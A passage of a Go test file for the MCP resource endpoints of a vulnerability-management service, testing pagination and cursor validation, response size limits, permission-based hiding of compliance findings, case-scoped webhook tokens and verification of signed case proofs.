	next, _ := first["nextCursor"].(string)
	if next == "" {
		t.Fatal("first page missing nextCursor")
	}
	seen := map[string]bool{}
	for _, raw := range pageA {
		seen[asMap(t, raw)["uri"].(string)] = true
	}
	cursor := next
	pages := 1
	for cursor != "" {
		page := evResultMap(t, evRequest(t, s, tokenA, "resources/list", map[string]any{"cursor": cursor}, nil))
		items := asSlice(t, page["resources"])
		if len(items) == 0 || len(items) > defaultResourcePageSize {
			t.Fatalf("page %d size = %d", pages+1, len(items))
		}
		for _, raw := range items {
			uri := asMap(t, raw)["uri"].(string)
			if seen[uri] {
				t.Fatalf("duplicate resource %q across pages", uri)
			}
			seen[uri] = true
		}
		cursor, _ = page["nextCursor"].(string)
		pages++
	}
	if len(seen) != 240 {
		t.Fatalf("total paginated resources = %d, want 240", len(seen))
	}
	if pages != 5 {
		t.Fatalf("pages = %d, want 5", pages)
	}

	evExpectError(t, evRequest(t, s, tokenA, "resources/list", map[string]any{"cursor": "not-a-cursor"}, nil), -32602, "Invalid params: invalid cursor")
	evExpectError(t, evRequest(t, s, tokenB, "resources/list", map[string]any{"cursor": next}, nil), -32602, "Invalid params: invalid cursor")
	evExpectError(t, evRequest(t, s, tokenA, "resources/list", map[string]any{"cursor": next + "x"}, nil), -32602, "Invalid params: invalid cursor")

	if err := st.EnsureWorkspace(context.Background(), models.Workspace{ID: "ws_cursor_other", Name: "Other"}); err != nil {
		t.Fatalf("EnsureWorkspace: %v", err)
	}
	if err := st.EnsureSystemRoles(context.Background(), "ws_cursor_other"); err != nil {
		t.Fatalf("EnsureSystemRoles: %v", err)
	}
	otherUser := evCreateOAuthUser(t, st, a, "ws_cursor_other", "other@example.com")
	otherToken := evCreateOAuthToken(t, st, a, "otk_res_other", otherUser, "ws_cursor_other", models.ReadOnlyPermissions())
	evExpectError(t, evRequest(t, s, otherToken, "resources/list", map[string]any{"cursor": next}, nil), -32602, "Invalid params: invalid cursor")
}

func TestResourceReadEnforces512KiBLimit(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	seedCasesWithFindings(t, st, models.DefaultWorkspaceID, "hst_big", []string{"case_big"}, map[string][]models.Finding{
		"case_big": {{
			ID:          "fnd_big",
			Category:    models.CategoryExposure,
			Title:       "Huge finding",
			Description: strings.Repeat("x", (512<<10)+1024),
		}},
	})
	token := createKey(t, a, "findings", models.PermFindingsRead)
	evExpectError(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_big/evidence", "detail": "full"}, nil),
		errCodeLimitExceeded, "resource response exceeds 512 KiB limit; narrow scope or use REST export")
}

func TestResourceCategoryProjectionHidesRestrictedCasesAndPredicates(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	seedCasesWithFindings(t, st, models.DefaultWorkspaceID, "hst_cat", []string{"case_logs", "case_comp", "case_mixed", "case_empty"}, map[string][]models.Finding{
		"case_logs": {{ID: "fnd_logs", Category: models.CategoryLogs, Severity: models.SeverityCritical}},
		"case_comp": {{ID: "fnd_comp_only", Category: models.CategoryCompliance, Severity: models.SeverityCritical}},
		"case_mixed": {
			{ID: "fnd_exp", Category: models.CategoryExposure, Severity: models.SeverityHigh},
			{ID: "fnd_comp", Category: models.CategoryCompliance, Severity: models.SeverityCritical},
		},
	})
	ctx := context.Background()
	c, err := st.GetCase(ctx, models.DefaultWorkspaceID, "case_mixed")
	if err != nil {
		t.Fatalf("GetCase: %v", err)
	}
	predSet := models.FrozenPredicateSet{
		Version:  1,
		CaseKind: models.CaseKindPackage,
		Predicates: []models.FrozenPredicate{
			{ID: "pred_exp", Family: "package", FindingID: "fnd_exp", RuleID: "rule.exp"},
			{ID: "pred_comp", Family: "package", FindingID: "fnd_comp", RuleID: "rule.comp"},
		},
	}
	predJSON, err := json.Marshal(predSet)
	if err != nil {
		t.Fatalf("marshal predicates: %v", err)
	}
	predVersion := 1
	nowMs := time.Now().UTC().UnixMilli()
	if _, err := st.RecordCaseChange(ctx, store.RecordCaseChangeParams{
		WorkspaceID:         models.DefaultWorkspaceID,
		CaseID:              c.ID,
		ExpectedCaseVersion: c.Version,
		NowMs:               nowMs,
		Change: models.CaseChange{
			ID:               "chg_mixed",
			IdempotencyKey:   "idem-mixed",
			RequestHash:      fixtureHash("req-mixed"),
			Kind:             models.CaseChangeKindCommit,
			RepositoryRef:    "github.com/acme/app",
			ChangeRef:        "c1",
			CommitDigest:     "sha1:" + strings.Repeat("a", 40),
			Phase:            models.CaseChangePhaseProposed,
			ActorKind:        "user",
			ActorID:          "alice",
			CreatedMs:        nowMs,
			PredicateVersion: &predVersion,
			PredicatesJSON:   string(predJSON),
		},
	}); err != nil {
		t.Fatalf("RecordCaseChange: %v", err)
	}

	findingsOnly := createKey(t, a, "findings-only", models.PermFindingsRead)
	withCompliance := createKey(t, a, "findings-compliance", models.PermFindingsRead, models.PermComplianceRead)
	proofsKey := createKey(t, a, "proofs-cat", models.PermFindingsRead, models.PermComplianceExport)

	list := evResultMap(t, evRequest(t, s, findingsOnly, "resources/list", map[string]any{"limit": 100}, nil))
	var listed []string
	for _, raw := range asSlice(t, list["resources"]) {
		listed = append(listed, asMap(t, raw)["uri"].(string))
	}
	rawList := strings.Join(listed, ",")
	if strings.Contains(rawList, "case_logs") || strings.Contains(rawList, "case_comp") {
		t.Fatalf("resources/list leaked hidden-category cases: %v", listed)
	}
	for _, want := range []string{"vulnfrog://cases/case_mixed", "vulnfrog://cases/case_mixed/evidence", "vulnfrog://cases/case_empty"} {
		found := false
		for _, uri := range listed {
			if uri == want {
				found = true
				break
			}
		}
		if !found {
			t.Fatalf("resources/list missing %q in %v", want, listed)
		}
	}

	for _, uri := range []string{
		"vulnfrog://cases/case_logs",
		"vulnfrog://cases/case_logs/evidence",
		"vulnfrog://cases/case_comp",
		"vulnfrog://cases/case_comp/evidence",
	} {
		evExpectError(t, evRequest(t, s, findingsOnly, "resources/read", map[string]any{"uri": uri}, nil),
			-32602, "Resource not found")
	}
	for _, uri := range []string{
		"vulnfrog://cases/case_logs",
		"vulnfrog://cases/case_logs/evidence",
		"vulnfrog://cases/case_logs/proofs",
	} {
		evExpectError(t, evRequest(t, s, proofsKey, "resources/read", map[string]any{"uri": uri}, nil),
			-32602, "Resource not found")
	}

	findingsSummary := readResourceContent(t, evResultMap(t, evRequest(t, s, findingsOnly, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_mixed"}, nil)))
	if findingsSummary["severity"] != string(models.SeverityHigh) || findingsSummary["active_finding_count"] != float64(1) {
		t.Fatalf("projected summary = severity %v count %v, want high/1", findingsSummary["severity"], findingsSummary["active_finding_count"])
	}
	fullSummary := readResourceContent(t, evResultMap(t, evRequest(t, s, withCompliance, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_mixed", "detail": "full"}, nil)))
	if fullSummary["severity"] != string(models.SeverityCritical) || fullSummary["active_finding_count"] != float64(2) {
		t.Fatalf("full summary = severity %v count %v, want critical/2", fullSummary["severity"], fullSummary["active_finding_count"])
	}

	evidence := readResourceContent(t, evResultMap(t, evRequest(t, s, findingsOnly, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_mixed/evidence", "detail": "full"}, nil)))
	active := asSlice(t, evidence["active_findings"])
	if len(active) != 1 || asMap(t, active[0])["id"] != "fnd_exp" {
		t.Fatalf("projected active findings = %+v, want only fnd_exp", active)
	}
	if evidence["severity"] != string(models.SeverityHigh) || evidence["active_finding_count"] != float64(1) {
		t.Fatalf("projected evidence severity/count = %v/%v", evidence["severity"], evidence["active_finding_count"])
	}
	rawEvidence, _ := json.Marshal(evidence)
	if strings.Contains(string(rawEvidence), "fnd_comp") || strings.Contains(string(rawEvidence), "pred_comp") {
		t.Fatalf("evidence leaked hidden compliance finding/predicate: %s", rawEvidence)
	}
	if frozen := asSlice(t, evidence["frozen_predicates"]); len(frozen) != 1 || asMap(t, frozen[0])["finding_id"] != "fnd_exp" {
		t.Fatalf("projected frozen predicates = %+v, want only fnd_exp", evidence["frozen_predicates"])
	}
	changes := asSlice(t, evidence["changes"])
	if len(changes) != 1 {
		t.Fatalf("projected changes = %+v, want 1", changes)
	}
	preds := asSlice(t, asMap(t, changes[0])["predicates"])
	if len(preds) != 1 || asMap(t, preds[0])["finding_id"] != "fnd_exp" {
		t.Fatalf("projected change predicates = %+v, want only fnd_exp", preds)
	}

	evidenceFull := readResourceContent(t, evResultMap(t, evRequest(t, s, withCompliance, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_mixed/evidence", "detail": "full"}, nil)))
	if active := asSlice(t, evidenceFull["active_findings"]); len(active) != 2 {
		t.Fatalf("full active findings = %d, want 2", len(active))
	}
	if frozen := asSlice(t, evidenceFull["frozen_predicates"]); len(frozen) != 2 {
		t.Fatalf("full frozen predicates = %d, want 2", len(frozen))
	}
}

func TestResourceReadRejectsEscaped512KiBOverflow(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	seedCasesWithFindings(t, st, models.DefaultWorkspaceID, "hst_escape", []string{"case_escape"}, map[string][]models.Finding{
		"case_escape": {{
			ID:          "fnd_escape",
			Category:    models.CategoryExposure,
			Title:       "Escaped finding",
			Description: strings.Repeat("\"", 150*1024),
		}},
	})
	token := createKey(t, a, "findings", models.PermFindingsRead)
	evExpectError(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_escape/evidence", "detail": "full"}, nil),
		errCodeLimitExceeded, "resource response exceeds 512 KiB limit; narrow scope or use REST export")
}

func TestResourceListPaginationBeyondThousandCases(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	const caseCount = 1001
	caseIDs := make([]string, 0, caseCount)
	findings := make(map[string][]models.Finding, caseCount)
	for i := 0; i < caseCount; i++ {
		id := fmt.Sprintf("case_bulk_%04d", i)
		caseIDs = append(caseIDs, id)
		findings[id] = nil
	}
	seedCasesWithFindings(t, st, models.DefaultWorkspaceID, "hst_bulk", caseIDs, findings)
	token := createKey(t, a, "bulk-reader", models.PermFindingsRead)

	seen := map[string]bool{}
	cursor := ""
	pages := 0
	for {
		params := map[string]any{"limit": 100}
		if cursor != "" {
			params["cursor"] = cursor
		}
		page := evResultMap(t, evRequest(t, s, token, "resources/list", params, nil))
		items := asSlice(t, page["resources"])
		for _, raw := range items {
			uri := asMap(t, raw)["uri"].(string)
			if seen[uri] {
				t.Fatalf("duplicate resource %q across pages", uri)
			}
			seen[uri] = true
		}
		pages++
		cursor, _ = page["nextCursor"].(string)
		if cursor == "" {
			break
		}
		if pages > 40 {
			t.Fatalf("pagination did not terminate after %d pages (seen=%d)", pages, len(seen))
		}
	}
	if len(seen) != caseCount*2 {
		t.Fatalf("paginated resources = %d, want %d", len(seen), caseCount*2)
	}
}

func TestResourceReadDetailModes(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	seedCaseResourceFixture(t, st, models.DefaultWorkspaceID, "hst_detail", "case_detail", "fnd_detail", models.CategoryExposure)
	token := createKey(t, a, "reader", models.PermFindingsRead, models.PermHostsRead)

	summary := readResourceContent(t, evResultMap(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_detail", "detail": "summary"}, nil)))
	if summary["detail"] != "summary" || summary["compact"] != true {
		t.Fatalf("detail=summary response = %+v", summary)
	}
	if _, ok := summary["target"]; ok {
		t.Fatalf("detail=summary included full target metadata: %+v", summary)
	}

	full := readResourceContent(t, evResultMap(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_detail", "detail": "full"}, nil)))
	if full["detail"] != "full" || full["compact"] != false {
		t.Fatalf("detail=full response = %+v", full)
	}
	if _, ok := full["target"]; !ok {
		t.Fatalf("detail=full missing target metadata: %+v", full)
	}

	evExpectError(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_detail", "compact": true, "detail": "full"}, nil),
		-32602, "Invalid params: conflicting parameters: compact=true cannot be combined with detail=full")
	evExpectError(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_detail", "detail": "brief"}, nil),
		-32602, "Invalid params: invalid detail: must be 'summary' or 'full'")
	evExpectError(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_detail", "bogus": true}, nil),
		-32602, "Invalid params")

	riskSummary := readResourceContent(t, evResultMap(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://hosts/hst_detail/risk", "detail": "summary"}, nil)))
	if riskSummary["detail"] != "summary" || riskSummary["compact"] != true {
		t.Fatalf("host risk detail=summary response = %+v", riskSummary)
	}
	riskFull := readResourceContent(t, evResultMap(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://hosts/hst_detail/risk", "detail": "full"}, nil)))
	if riskFull["detail"] != "full" {
		t.Fatalf("host risk detail=full response = %+v", riskFull)
	}
}

func TestCaseWakeupDeliveredTokenScopesBothProtocols(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	s.wakeups = wakeups.NewDispatcher(st, a, nil)
	if err := s.wakeups.SetCanonicalBaseURL(s.baseURL); err != nil {
		t.Fatalf("SetCanonicalBaseURL: %v", err)
	}
	ctx := context.Background()
	ws := models.DefaultWorkspaceID
	seedCasesWithFindings(t, st, ws, "hst_wake_scopes", []string{"case_wake_a", "case_wake_b"}, map[string][]models.Finding{
		"case_wake_a": {{ID: "fnd_wake_a", Category: models.CategoryExposure, Severity: models.SeverityHigh}},
		"case_wake_b": {{ID: "fnd_wake_b", Category: models.CategoryExposure, Severity: models.SeverityHigh}},
	})
	host, err := st.GetHost(ctx, ws, "hst_wake_scopes")
	if err != nil {
		t.Fatalf("GetHost: %v", err)
	}
	caseA, err := st.GetCase(ctx, ws, "case_wake_a")
	if err != nil {
		t.Fatalf("GetCase: %v", err)
	}
	findingA, err := st.GetFinding(ctx, ws, "fnd_wake_a")
	if err != nil {
		t.Fatalf("GetFinding: %v", err)
	}
	writer := createKey(t, a, "wakeup-delivery-writer", append([]string{models.PermAlertsWrite}, models.ReadOnlyPermissions()...)...)
	ts, received, headers := newWakeupTargetWithHeaders(t)
	if _, text, isErr := callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"name":              "case scoped wakeup",
		"target_type":       "agent_webhook",
		"include_mcp_token": true,
		"events":            []string{models.WakeupEventFindingOpened},
		"config":            map[string]string{"url": ts.URL},
	}); isErr {
		t.Fatalf("upsert_wakeup error: %s", text)
	}
	events := s.wakeups.DispatchCase(ctx, ws, *host, *caseA, findingA, models.WakeupEventFindingOpened, s.baseURL)
	if len(events) != 1 || events[0].Status != "sent" {
		t.Fatalf("DispatchCase events = %+v, want one sent event", events)
	}
	<-received
	deliveredHeaders := <-headers
	token := deliveredHeaders.Get("X-Vulnfrog-MCP-Token")
	if !strings.HasPrefix(token, "vfo_") {
		t.Fatalf("delivered X-Vulnfrog-MCP-Token = %q, want vfo_ token", token)
	}

	for _, modern := range []bool{false, true} {
		protocol := "2025-03-26"
		if modern {
			protocol = modernProtocolVersion
		}
		requestHeaders := func(method, name string) map[string]string {
			if !modern {
				return nil
			}
			return evModernHeaders(method, name)
		}
		read := func(uri string) *httptest.ResponseRecorder {
			return evRequest(t, s, token, "resources/read", map[string]any{"uri": uri}, requestHeaders("resources/read", uri))
		}

		summary := readResourceContent(t, evResultMap(t, read("vulnfrog://cases/case_wake_a")))
		if summary["case_id"] != "case_wake_a" {
			t.Fatalf("%s bound case summary = %+v", protocol, summary)
		}
		evidence := readResourceContent(t, evResultMap(t, read("vulnfrog://cases/case_wake_a/evidence")))
		active := asSlice(t, evidence["active_findings"])
		if len(active) != 1 || asMap(t, active[0])["id"] != "fnd_wake_a" {
			t.Fatalf("%s bound case evidence active findings = %+v", protocol, active)
		}
		for _, uri := range []string{
			"vulnfrog://cases/case_wake_b",
			"vulnfrog://cases/case_wake_b/evidence",
			"vulnfrog://cases/case_wake_a/proofs",
		} {
			evExpectError(t, read(uri), errCodeForbidden, caseTokenForbiddenMessage)
		}
		toolRec := evRequest(t, s, token, "tools/call", map[string]any{
			"name": "list_hosts", "arguments": map[string]any{},
		}, requestHeaders("tools/call", "list_hosts"))
		evExpectError(t, toolRec, errCodeForbidden, caseTokenForbiddenMessage)

		streamRec := evRequest(t, s, token, "events/stream", map[string]any{
			"name": store.SignalKindRuntimeDetected,
		}, requestHeaders("events/stream", store.SignalKindRuntimeDetected))
		evExpectError(t, streamRec, errCodeForbidden, caseTokenForbiddenMessage)
	}
}

type proofFixtureFinding struct {
	id       string
	category models.FindingCategory
}

type verifiedProofFixture struct {
	pubKey     *ecdsa.PublicKey
	proof      models.CaseProof
	checkpoint *proof.GovernanceCheckpoint
}

func createVerifiedProofFixture(t *testing.T, st store.Store, workspaceID, hostID, caseID string, findings []proofFixtureFinding) verifiedProofFixture {
	t.Helper()
	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)
	nowMs := now.UnixMilli()
	baselineSnapshot := "snap_base_" + caseID
	snapshotID := "snap_ver_" + caseID
	epoch := "epoch_" + caseID
	changeID := "chg_" + caseID
	govEventID := "aud_" + caseID
	proofID := "prf_" + caseID

	if err := st.UpsertHost(ctx, models.Host{
		ID: hostID, WorkspaceID: workspaceID, Hostname: hostID + "-host",
		Status: models.HostStatusOnline, LatestSnapshotID: baselineSnapshot, Revision: 2,
		LastHeartbeatAt: now, CreatedAt: now,
	}); err != nil {
		t.Fatalf("UpsertHost: %v", err)
	}
	c := models.Case{
		WorkspaceID: workspaceID, ID: caseID, HostID: hostID, Hostname: hostID + "-host",
		CaseKey:    fixtureHash("proof-case-key:" + workspaceID + ":" + caseID),
		MemberHash: fixtureHash("proof-member:" + workspaceID + ":" + caseID),
		Kind:       models.CaseKindPackage,
		Target:     models.CaseTarget{Kind: models.CaseKindPackage, PackageName: "openssl"},
		State:      models.CaseStateOpen, Severity: models.SeverityHigh,
		CreatedMs: nowMs, UpdatedMs: nowMs, LastSeenMs: nowMs,
	}
	links := make([]models.CaseFinding, 0, len(findings))
	preds := make([]models.FrozenPredicate, 0, len(findings))
	closure := make([]models.CaseProofClosureFinding, 0, len(findings))
	results := make([]proof.PredicateResult, 0, len(findings))
	modelFindings := make([]models.Finding, 0, len(findings))
	for _, f := range findings {
		modelFindings = append(modelFindings, models.Finding{
			ID: f.id, Fingerprint: "fp-" + f.id, RuleID: "rule-" + f.id,
			Category: f.category, Title: "Finding " + f.id, Severity: models.SeverityHigh,
			Status: models.FindingStatusOpen, Hostname: hostID + "-host", SnapshotID: baselineSnapshot,
			FirstSeenAt: now, LastSeenAt: now,
		})
		links = append(links, models.CaseFinding{
			WorkspaceID: workspaceID, CaseID: caseID, FindingID: f.id,
			Fingerprint: "fp-" + f.id, RuleID: "rule-" + f.id, Category: f.category,
			TargetHash: fixtureHash("proof-target:" + f.id), FirstSeenMs: nowMs, LastSeenMs: nowMs,
			Active: true, EvidenceHash: fixtureHash("proof-evidence-link:" + f.id),
		})
		predID := "pred_" + f.id
		preds = append(preds, models.FrozenPredicate{ID: predID, Family: "package", FindingID: f.id, RuleID: "rule-" + f.id})
		closure = append(closure, models.CaseProofClosureFinding{
			FindingID: f.id, Fingerprint: "fp-" + f.id, RuleID: "rule-" + f.id,
			Category: f.category, Title: "Finding " + f.id, Severity: models.SeverityHigh,
			FirstSeenAt: now, HostID: hostID, Hostname: hostID + "-host",
		})
		results = append(results, proof.PredicateResult{
			ID: predID, Family: "package", Status: "passed",
			EvidenceRefs: []proof.EvidenceRef{{
				Kind: "package_inventory", Collector: "packages", ID: f.id,
				Hash: "sha256:" + hex.EncodeToString(fixtureHash("proof-evidence-ref:"+predID)),
			}},
		})
	}
	if _, err := st.UpsertFindings(ctx, workspaceID, hostID, modelFindings, now); err != nil {
		t.Fatalf("UpsertFindings: %v", err)
	}
	host, err := st.GetHost(ctx, workspaceID, hostID)
	if err != nil {
		t.Fatalf("GetHost: %v", err)
	}
	state, err := st.GetHostCaseState(ctx, workspaceID, hostID)
	if err != nil {
		t.Fatalf("GetHostCaseState: %v", err)
	}
	if err := st.ApplyHostCaseReconciliation(ctx, store.CaseReconcileHostUpdate{
		WorkspaceID:            workspaceID,
		HostID:                 hostID,
		ExpectedCaseGeneration: state.CaseGeneration,
		ExpectedHostRevision:   host.Revision,
		ExpectedSnapshotID:     state.VerificationSnapshotID,
		NowMs:                  nowMs,
		UpsertCases:            []models.Case{c},
		CaseFindings:           map[string][]models.CaseFinding{caseID: links},
		ClearCasePending:       true,
	}); err != nil {
		t.Fatalf("ApplyHostCaseReconciliation: %v", err)
	}
	if _, _, err := st.CommitHostAnalysisWithOrigin(ctx, workspaceID, hostID, host.Revision, models.OriginPolicy, "", nil, nil, now); err != nil {
		t.Fatalf("CommitHostAnalysisWithOrigin: %v", err)
	}
	reconciled, err := st.GetCase(ctx, workspaceID, caseID)
	if err != nil {
		t.Fatalf("GetCase: %v", err)
	}
	changeState, err := st.GetHostCaseState(ctx, workspaceID, hostID)
	if err != nil {
		t.Fatalf("GetHostCaseState: %v", err)
	}
	predJSON, err := json.Marshal(models.FrozenPredicateSet{Version: 1, CaseKind: models.CaseKindPackage, Predicates: preds})
	if err != nil {
		t.Fatalf("marshal predicates: %v", err)
	}
	deployRev := int64(2)
	predicateVersion := 1
	dep, err := st.RecordCaseChange(ctx, store.RecordCaseChangeParams{
		WorkspaceID: workspaceID, CaseID: caseID, ExpectedCaseVersion: reconciled.Version,
		ExpectedCaseGeneration: changeState.CaseGeneration,
		Change: models.CaseChange{
			ID: changeID, IdempotencyKey: "idem-" + changeID, RequestHash: fixtureHash("proof-req:" + changeID),
			Kind: models.CaseChangeKindCommit, RepositoryRef: "github.com/acme/app", ChangeRef: "refs/heads/main",
			CommitDigest: "sha1:" + strings.Repeat("a", 40), Phase: models.CaseChangePhaseDeployed,
			ActorKind: "user", ActorID: "alice", CreatedMs: nowMs,
			DeploymentRevision: &deployRev, BaselineSnapshotID: baselineSnapshot,
			BaselineMemberHash: append([]byte(nil), reconciled.MemberHash...),
			PredicateVersion:   &predicateVersion, PredicatesJSON: string(predJSON),
		},
		NewEvidenceEpoch: epoch, NowMs: nowMs + 1,
	})
	if err != nil {
		t.Fatalf("RecordCaseChange: %v", err)
	}
	hostMeta := models.Host{ID: hostID, Hostname: hostID + "-host"}
	if _, _, err := st.AcceptSnapshotWithEvidenceAtomic(ctx, workspaceID, hostMeta,
		models.Snapshot{ID: snapshotID, CollectedAt: now, CreatedAt: now}, nil, nil,
		&models.SnapshotEvidenceMeta{
			WorkspaceID: workspaceID, SnapshotID: snapshotID, HostID: hostID,
			EvidenceEpoch: epoch, CollectorsJSON: `{"osv":"ok"}`, CreatedMs: nowMs,
			CollectedAtPresent: true,
		}, false, "", 0); err != nil {
		t.Fatalf("AcceptSnapshotWithEvidenceAtomic: %v", err)
	}
	currentHost, err := st.GetHost(ctx, workspaceID, hostID)
	if err != nil {
		t.Fatalf("GetHost: %v", err)
	}
	if _, _, err := st.CommitHostAnalysisWithEvidence(ctx, workspaceID, hostID, currentHost.Revision, models.OriginSnapshot, snapshotID, false, true, nil, nil, now); err != nil {
		t.Fatalf("CommitHostAnalysisWithEvidence: %v", err)
	}
	hstate, err := st.GetHostCaseState(ctx, workspaceID, hostID)
	if err != nil {
		t.Fatalf("GetHostCaseState: %v", err)
	}

	privPEM, _, _, err := proof.GenerateKeyPair()
	if err != nil {
		t.Fatalf("GenerateKeyPair: %v", err)
	}
	priv, err := proof.ParsePrivateKeyPEM(privPEM)
	if err != nil {
		t.Fatalf("ParsePrivateKeyPEM: %v", err)
	}
	memberHash := dep.Case.MemberHash
	evidenceHash := fixtureHash("proof-evidence:" + caseID)
	signed, err := proof.Sign(proof.Payload{
		Schema: proof.SchemaVersion, WorkspaceID: workspaceID, CaseID: caseID,
		ChangeID: changeID, HostID: hostID, SnapshotID: snapshotID,
		HostRevision:     hstate.Revision,
		MemberHash:       "sha256:" + hex.EncodeToString(memberHash),
		EvidenceHash:     "sha256:" + hex.EncodeToString(evidenceHash),
		PredicateVersion: 1, VerifierVersion: "v1",
		ObservedAtMs: nowMs, VerifiedAtMs: nowMs + 10,
		GovernanceEventID: govEventID, Result: "passed", Predicates: results,
	}, priv)
	if err != nil {
		t.Fatalf("proof.Sign: %v", err)
	}
	closureJSON, err := json.Marshal(closure)
	if err != nil {
		t.Fatalf("marshal closure: %v", err)
	}
	proofModel := models.CaseProof{
		WorkspaceID: workspaceID, ID: proofID, CaseID: caseID, ChangeID: changeID,
		SnapshotID: snapshotID, HostRevision: hstate.Revision, PredicateVersion: 1,
		VerifierVersion: "v1", ObservedMs: nowMs, VerifiedMs: nowMs + 10,
		MemberHash: append([]byte(nil), memberHash...), EvidenceHash: evidenceHash,
		PayloadJSON: signed.PayloadJSON, PayloadHash: append([]byte(nil), signed.PayloadHash[:]...),
		SignatureDER: append([]byte(nil), signed.SignatureDER...), SigningKeyID: signed.SigningKeyID,
		GovernanceEventID: govEventID, ClosureFindingsJSON: string(closureJSON),
	}
	committed, err := st.CommitCaseVerification(ctx, store.CommitCaseVerificationParams{
		WorkspaceID: workspaceID, SigningPublicKey: &priv.PublicKey, CaseID: caseID,
		ExpectedCaseVersion: dep.Case.Version, ExpectedHostRev: hstate.Revision,
		ExpectedSnapshotID: snapshotID, ExpectedChangeID: changeID,
		ExpectedCaseGeneration: hstate.CaseGeneration, ExpectedEvidenceEpoch: epoch,
		ExpectedMemberHash: memberHash, Proof: proofModel,
		GovernanceAudit: store.GovernanceAuditAppendParams{
			WorkspaceID: workspaceID, EventID: govEventID, EventTimeMs: nowMs + 10,
			PayloadHash: sha256.Sum256([]byte("audit:" + govEventID)), PayloadJSON: `{"event":"case.verified"}`,
		},
		NowMs: nowMs + 10,
	})
	if err != nil {
		t.Fatalf("CommitCaseVerification: %v", err)
	}
	return verifiedProofFixture{
		pubKey: &priv.PublicKey,
		proof:  committed.Proof,
		checkpoint: &proof.GovernanceCheckpoint{
			WorkspaceID: workspaceID,
			Seq:         committed.Proof.GovernanceSeq,
			EntryHash:   hex.EncodeToString(committed.Proof.GovernanceEntryHash),
		},
	}
}

func TestResourceProofsEnvelopeVerifiesDirectly(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	fx := createVerifiedProofFixture(t, st, models.DefaultWorkspaceID, "hst_proof_verify", "case_proof_verify", []proofFixtureFinding{
		{id: "fnd_proof_verify", category: models.CategoryCVE},
	})
	token := createKey(t, a, "proofs-verify", models.PermComplianceExport, models.PermFindingsRead)
	rec := evRequest(t, s, token, "resources/read", map[string]any{
		"uri": "vulnfrog://cases/case_proof_verify/proofs", "detail": "full",
	}, nil)
	text := readResourceText(t, evResultMap(t, rec))
	var body struct {
		Proofs    []models.CaseProof      `json:"proofs"`
		Envelopes []proof.OfflineEnvelope `json:"envelopes"`
	}
	if err := json.Unmarshal([]byte(text), &body); err != nil {
		t.Fatalf("decode proofs resource: %v", err)
	}
	if len(body.Proofs) != 1 || len(body.Envelopes) != 1 {
		t.Fatalf("proofs = %d, envelopes = %d, want 1 each", len(body.Proofs), len(body.Envelopes))
	}
	env := body.Envelopes[0]
	if strings.HasPrefix(env.GovernanceEntryHash, "sha256:") || len(env.GovernanceEntryHash) != 64 {
		t.Fatalf("envelope governance_entry_hash = %q, want bare 64-char hex", env.GovernanceEntryHash)
	}
	detail, err := proof.VerifyEnvelopeDetailed(env, fx.pubKey, fx.checkpoint)
	if err != nil {
		t.Fatalf("VerifyEnvelopeDetailed: %v (envelope=%+v)", err, env)
	}
	if !detail.SignatureVerified || !detail.CheckpointMatched || !detail.GovernanceReceiptVerified {
		t.Fatalf("verify flags = signature:%v checkpoint:%v receipt:%v", detail.SignatureVerified, detail.CheckpointMatched, detail.GovernanceReceiptVerified)
	}
	if detail.Payload == nil || detail.Payload.CaseID != "case_proof_verify" || body.Proofs[0].ID != fx.proof.ID {
		t.Fatalf("verified payload = %+v", detail.Payload)
	}
}

func TestResourceProofsWithholdMixedCategoryProofs(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	fx := createVerifiedProofFixture(t, st, models.DefaultWorkspaceID, "hst_mixed_proof", "case_mixed_proof", []proofFixtureFinding{
		{id: "fnd_exp_proof", category: models.CategoryExposure},
		{id: "fnd_comp_proof", category: models.CategoryCompliance},
	})
	restricted := createKey(t, a, "proofs-restricted", models.PermComplianceExport, models.PermFindingsRead)
	for _, params := range []map[string]any{
		{"uri": "vulnfrog://cases/case_mixed_proof/proofs"},
		{"uri": "vulnfrog://cases/case_mixed_proof/proofs", "detail": "full"},
	} {
		rec := evRequest(t, s, restricted, "resources/read", params, nil)
		text := readResourceText(t, evResultMap(t, rec))
		var body struct {
			Proofs    []any `json:"proofs"`
			Envelopes []any `json:"envelopes"`
		}
		if err := json.Unmarshal([]byte(text), &body); err != nil {
			t.Fatalf("decode proofs resource: %v", err)
		}
		if len(body.Proofs) != 0 || len(body.Envelopes) != 0 {
			t.Fatalf("mixed-category proof leaked: proofs=%d envelopes=%d", len(body.Proofs), len(body.Envelopes))
		}
		for _, forbidden := range []string{fx.proof.ID, "fnd_comp_proof", "pred_fnd_comp_proof"} {
			if strings.Contains(rec.Body.String(), forbidden) {
				t.Fatalf("restricted proofs response leaked %q: %s", forbidden, rec.Body.String())
			}
		}
	}
	full := createKey(t, a, "proofs-full-category", models.PermComplianceExport, models.PermFindingsRead, models.PermComplianceRead)
	rec := evRequest(t, s, full, "resources/read", map[string]any{
		"uri": "vulnfrog://cases/case_mixed_proof/proofs", "detail": "full",
	}, nil)
	text := readResourceText(t, evResultMap(t, rec))
	var body struct {
		Proofs    []any `json:"proofs"`
		Envelopes []any `json:"envelopes"`
	}
